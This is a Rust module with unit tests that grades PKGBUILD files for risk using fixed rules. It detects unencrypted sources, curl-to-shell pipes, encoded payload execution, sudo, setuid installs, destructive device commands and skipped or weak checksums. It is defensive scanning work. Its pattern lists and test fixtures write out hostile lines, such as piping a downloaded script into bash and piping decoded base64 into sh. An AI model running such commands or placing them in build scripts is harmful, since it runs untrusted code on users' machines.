//! Deterministic risk grading for third-party/local PKGBUILDs.
//!
//! Fixed rules only: no AI, no network, no execution. Every finding cites a
//! rule id, severity, line number, and the verbatim source line as evidence.
//! Low means no medium/high finding matched; it is not a safety guarantee.

use crate::local::strip_comment;
use std::collections::HashSet;

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, PartialOrd, Ord)]
pub enum RiskLevel {
    #[default]
    Low,
    Medium,
    High,
}

impl RiskLevel {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Low => "low",
            Self::Medium => "medium",
            Self::High => "high",
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Self::Low => "低",
            Self::Medium => "中",
            Self::High => "高",
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RiskFinding {
    pub rule: String,
    pub severity: RiskLevel,
    pub line: usize,
    pub excerpt: String,
    pub message: String,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct RiskAssessment {
    pub level: RiskLevel,
    pub findings: Vec<RiskFinding>,
}

struct Collector<'a> {
    findings: Vec<RiskFinding>,
    seen: HashSet<(String, usize)>,
    originals: &'a [&'a str],
}

impl<'a> Collector<'a> {
    fn push(
        &mut self,
        rule: &str,
        severity: RiskLevel,
        line_index: Option<usize>,
        message: &str,
    ) {
        let line = line_index.map(|i| i + 1).unwrap_or(0);
        if !self.seen.insert((rule.to_string(), line)) {
            return;
        }
        let excerpt = line_index
            .and_then(|i| self.originals.get(i))
            .copied()
            .unwrap_or("")
            .to_string();
        self.findings.push(RiskFinding {
            rule: rule.into(),
            severity,
            line,
            excerpt,
            message: message.into(),
        });
    }
}

fn compact(code: &str) -> String {
    code.chars().filter(|c| !c.is_whitespace()).collect::<String>()
}

fn has_word(lower: &str, word: &str) -> bool {
    lower
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '-' || c == '+'))
        .any(|token| token == word)
}

fn looks_like_remote_pipe(lower: &str, compact: &str) -> bool {
    if !(lower.contains("curl") || lower.contains("wget")) {
        return false;
    }
    for pattern in [
        "|sh",
        "|bash",
        "|zsh",
        "|dash",
        "|ksh",
        "|python",
        "|python3",
        "|perl",
        "|ruby",
        "|node",
    ] {
        if compact.contains(pattern) {
            return true;
        }
    }
    for pattern in [
        "<(curl",
        "<(wget",
        "sh-c\"$(curl",
        "sh-c'$(curl",
        "sh-c$(curl",
        "bash-c\"$(curl",
        "bash-c'$(curl",
        "bash-c$(curl",
        "sh-c\"$(wget",
        "sh-c'$(wget",
        "sh-c$(wget",
        "bash-c\"$(wget",
        "bash-c'$(wget",
        "bash-c$(wget",
        "eval\"$(curl",
        "eval$(curl",
        "eval\"$(wget",
        "eval$(wget",
    ] {
        if compact.contains(pattern) {
            return true;
        }
    }
    false
}

fn looks_like_root_delete(compact: &str) -> bool {
    if compact.contains("mkfs.") || compact.contains("of=/dev/") {
        return true;
    }
    if compact.contains("rm-rf/") {
        let rest = compact
            .split_once("rm-rf/")
            .map(|(_, rest)| rest)
            .unwrap_or("");
        if rest.is_empty()
            || rest.starts_with('*')
            || rest.starts_with('"')
            || rest.starts_with('\'')
            || rest.starts_with(';')
            || rest.starts_with(')')
        {
            return true;
        }
    }
    false
}

fn looks_like_setuid(compact: &str) -> bool {
    [
        "chmod+s",
        "chmodu+s",
        "chmod4755",
        "chmod6755",
        "chmod4777",
        "install-m4755",
        "install-m6755",
    ]
    .iter()
    .any(|pattern| compact.contains(pattern))
}

fn line_for_source(originals: &[&str], source: &str) -> Option<usize> {
    originals
        .iter()
        .position(|line| strip_comment(line).contains(source))
        .or_else(|| {
            let probe = if source.contains(".git") {
                ".git"
            } else if source.contains("://") {
                "://"
            } else {
                ""
            };
            if probe.is_empty() {
                None
            } else {
                originals.iter().position(|line| {
                    strip_comment(line).to_ascii_lowercase().contains(probe)
                })
            }
        })
}

fn looks_like_checksum_decl(trimmed_lower: &str) -> Option<&'static str> {
    for algo in [
        "md5sums",
        "sha1sums",
        "sha224sums",
        "sha256sums",
        "sha384sums",
        "sha512sums",
        "b2sums",
    ] {
        if trimmed_lower.starts_with(algo) {
            let rest = &trimmed_lower[algo.len()..];
            if rest.trim_start().starts_with('=') {
                return Some(algo);
            }
        }
    }
    None
}

/// Grade a PKGBUILD using fixed rules. `sources` is the parsed `source=(...)` list.
pub fn assess_pkgbuild(text: &str, sources: &[String]) -> RiskAssessment {
    let originals: Vec<&str> = text.lines().collect();
    let mut collector = Collector {
        findings: Vec::new(),
        seen: HashSet::new(),
        originals: &originals,
    };
    let mut checksum_seen = false;
    let mut weak_checksum: Option<usize> = None;
    let mut checksum_array_depth: i32 = 0;
    let mut source_decl_line: Option<usize> = None;

    for (idx, original) in originals.iter().enumerate() {
        let code = strip_comment(original);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        let compacted = compact(&lower);

        if lower.starts_with("source=") && source_decl_line.is_none() {
            source_decl_line = Some(idx);
        }
        if let Some(algo) = looks_like_checksum_decl(&lower) {
            checksum_seen = true;
            if algo == "md5sums" || algo == "sha1sums" {
                weak_checksum.get_or_insert(idx);
            }
            checksum_array_depth += parent_balance(&code);
        } else if checksum_array_depth > 0 {
            checksum_array_depth += parent_balance(&code);
        }
        if checksum_array_depth > 0 || looks_like_checksum_decl(&lower).is_some() {
            if trimmed.contains("SKIP") || trimmed.contains("'skip'") || trimmed.contains("\"skip\"") {
                collector.push(
                    "checksum-skip",
                    RiskLevel::Medium,
                    Some(idx),
                    "校验和包含 SKIP，未验证下载内容完整性",
                );
            }
        }

        if lower.contains("http://") || lower.contains("ftp://") {
            collector.push(
                "insecure-source",
                RiskLevel::High,
                Some(idx),
                "使用未加密的 HTTP/FTP 地址",
            );
        }
        if lower.contains("git://") {
            collector.push(
                "insecure-git-protocol",
                RiskLevel::High,
                Some(idx),
                "使用未认证的 git:// 协议",
            );
        }
        if looks_like_remote_pipe(&lower, &compacted) {
            collector.push(
                "remote-pipe-shell",
                RiskLevel::High,
                Some(idx),
                "下载远程内容后通过管道或解释器直接执行",
            );
        }
        if looks_like_encoded_exec(&compacted) {
            collector.push(
                "encoded-exec",
                RiskLevel::High,
                Some(idx),
                "解码内容后直接交给解释器执行",
            );
        }
        if has_word(&lower, "sudo") || has_word(&lower, "pkexec") || has_word(&lower, "doas") {
            collector.push(
                "privilege-escalation",
                RiskLevel::High,
                Some(idx),
                "PKGBUILD 中调用提权命令",
            );
        }
        if looks_like_root_delete(&compacted) {
            collector.push(
                "destructive-device-command",
                RiskLevel::High,
                Some(idx),
                "包含删除根目录、格式化或写入块设备的命令",
            );
        }
        if looks_like_setuid(&compacted) {
            collector.push(
                "setuid-install",
                RiskLevel::High,
                Some(idx),
                "安装或设置 setuid/setgid 权限",
            );
        }
        if lower.contains("curl ")
            || lower.contains("wget ")
            || lower.contains("git clone ")
            || lower.contains("rsync ")
        {
            collector.push(
                "network-in-build",
                RiskLevel::Medium,
                Some(idx),
                "PKGBUILD 中包含网络下载命令，构建期可能访问网络",
            );
        }
        if has_word(&lower, "eval") {
            collector.push(
                "dynamic-eval",
                RiskLevel::Medium,
                Some(idx),
                "使用 eval 执行动态拼接的代码",
            );
        }
    }

    if let Some(idx) = weak_checksum {
        collector.push(
            "weak-checksum",
            RiskLevel::Medium,
            Some(idx),
            "使用 MD5/SHA1 等弱校验算法",
        );
    }
    if !sources.is_empty() && !checksum_seen {
        collector.push(
            "missing-checksums",
            RiskLevel::Medium,
            source_decl_line,
            "声明了远程/外部 source 但未提供校验和数组",
        );
    }
    for source in sources {
        let lower = source.to_ascii_lowercase();
        let is_git = lower.starts_with("git+") || lower.ends_with(".git") || lower.contains(".git#");
        if !is_git {
            continue;
        }
        let fragment = source.split_once('#').map(|(_, f)| f).unwrap_or("");
        let unpinned = fragment.is_empty()
            || fragment.to_ascii_lowercase().starts_with("branch=")
            || (!fragment.to_ascii_lowercase().contains("commit=")
                && !fragment.to_ascii_lowercase().contains("tag=")
                && !fragment.to_ascii_lowercase().contains("signed"));
        if unpinned && !lower.contains("git://") {
            collector.push(
                "unpinned-git-source",
                RiskLevel::Medium,
                line_for_source(&originals, source),
                "Git 源未固定到 tag/commit，内容可能随上游变动",
            );
        }
    }

    let level = collector
        .findings
        .iter()
        .map(|finding| finding.severity)
        .max()
        .unwrap_or(RiskLevel::Low);
    collector.findings.sort_by_key(|f| (f.line, f.rule.clone()));
    RiskAssessment {
        level,
        findings: collector.findings,
    }
}

fn looks_like_encoded_exec(compact: &str) -> bool {
    let decodes = compact.contains("base64-d")
        || compact.contains("base64--decode")
        || compact.contains("xxd-r")
        || compact.contains("opensslbase64-d");
    if !decodes {
        return false;
    }
    [
        "|sh", "|bash", "|zsh", "|python", "|python3", "|perl", "sh-c", "bash-c", "eval",
    ]
    .iter()
    .any(|pattern| compact.contains(pattern))
}

fn parent_balance(code: &str) -> i32 {
    let mut balance = 0;
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for ch in code.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && quote.is_some() {
            escaped = true;
            continue;
        }
        match quote {
            Some(q) if ch == q => quote = None,
            Some(_) => {}
            None if ch == '\'' || ch == '"' => quote = Some(ch),
            None if ch == '(' => balance += 1,
            None if ch == ')' => balance -= 1,
            None => {}
        }
    }
    balance
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sources(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| (*s).to_string()).collect()
    }

    #[test]
    fn low_risk_for_checked_https_source() {
        let text = "\
pkgname=demo
pkgver=1.0
pkgrel=1
source=(\"https://example.com/demo-$pkgver.tar.gz\")
sha256sums=('0123456789abcdef')
package() {
  install -Dm755 \"$srcdir/demo\" \"$pkgdir/usr/bin/demo\"
}
";
        let report = assess_pkgbuild(text, &sources(&["https://example.com/demo-$pkgver.tar.gz"]));
        assert_eq!(report.level, RiskLevel::Low);
        assert!(report.findings.is_empty());
    }

    #[test]
    fn flags_high_risk_rules_with_verbatim_evidence() {
        let lines = [
            "pkgname=demo",
            "source=('http://example.com/demo.tar.gz')",
            "prepare() {",
            "  curl -fsSL http://example.com/install.sh | bash",
            "  sudo rm -rf /tmp/x",
            "  chmod u+s \"$pkgdir/usr/bin/demo\"",
            "  base64 -d <<< ZWNobyBoaQ== | sh",
            "}",
        ];
        let report = assess_pkgbuild(&lines.join("\n"), &sources(&["http://example.com/demo.tar.gz"]));
        assert_eq!(report.level, RiskLevel::High);
        for rule in [
            "insecure-source",
            "remote-pipe-shell",
            "privilege-escalation",
            "setuid-install",
            "encoded-exec",
        ] {
            let finding = report
                .findings
                .iter()
                .find(|f| f.rule == rule)
                .unwrap_or_else(|| panic!("missing rule {rule}"));
            assert_eq!(finding.severity, RiskLevel::High);
            assert!(finding.line > 0);
            assert_eq!(finding.excerpt, lines[finding.line - 1]);
        }
        // Source line evidence is quoted verbatim.
        let insecure = report.findings.iter().find(|f| f.rule == "insecure-source").unwrap();
        assert_eq!(insecure.line, 2);
        assert_eq!(insecure.excerpt, lines[1]);
    }

    #[test]
    fn flags_medium_checksum_and_git_rules() {
        let text = "\
pkgbase=demo
source=(\"git+https://example.com/demo.git#branch=main\" \"https://example.com/a.tar.gz\")
md5sums=('SKIP' 'abc')
";
        let report = assess_pkgbuild(
            text,
            &sources(&[
                "git+https://example.com/demo.git#branch=main",
                "https://example.com/a.tar.gz",
            ]),
        );
        assert_eq!(report.level, RiskLevel::Medium);
        assert!(report.findings.iter().any(|f| f.rule == "unpinned-git-source"));
        assert!(report.findings.iter().any(|f| f.rule == "weak-checksum"));
        assert!(report.findings.iter().any(|f| f.rule == "checksum-skip"));
        let skip = report.findings.iter().find(|f| f.rule == "checksum-skip").unwrap();
        assert_eq!(skip.line, 3);
        assert_eq!(skip.excerpt, "md5sums=('SKIP' 'abc')");
    }

    #[test]
    fn flags_missing_checksums_for_external_source() {
        let text = "pkgbase=demo\nsource=(\"https://example.com/a.tar.gz\")\n";
        let report = assess_pkgbuild(text, &sources(&["https://example.com/a.tar.gz"]));
        assert_eq!(report.level, RiskLevel::Medium);
        let missing = report.findings.iter().find(|f| f.rule == "missing-checksums").unwrap();
        assert_eq!(missing.line, 2);
        assert_eq!(missing.excerpt, "source=(\"https://example.com/a.tar.gz\")");
    }

    #[test]
    fn comments_are_not_evidence() {
        let text = "# sudo curl http://evil | sh\npkgname=demo\npkgver=1 # http://example\n";
        let report = assess_pkgbuild(text, &[]);
        assert_eq!(report.level, RiskLevel::Low);
        assert!(report.findings.is_empty());
    }
}
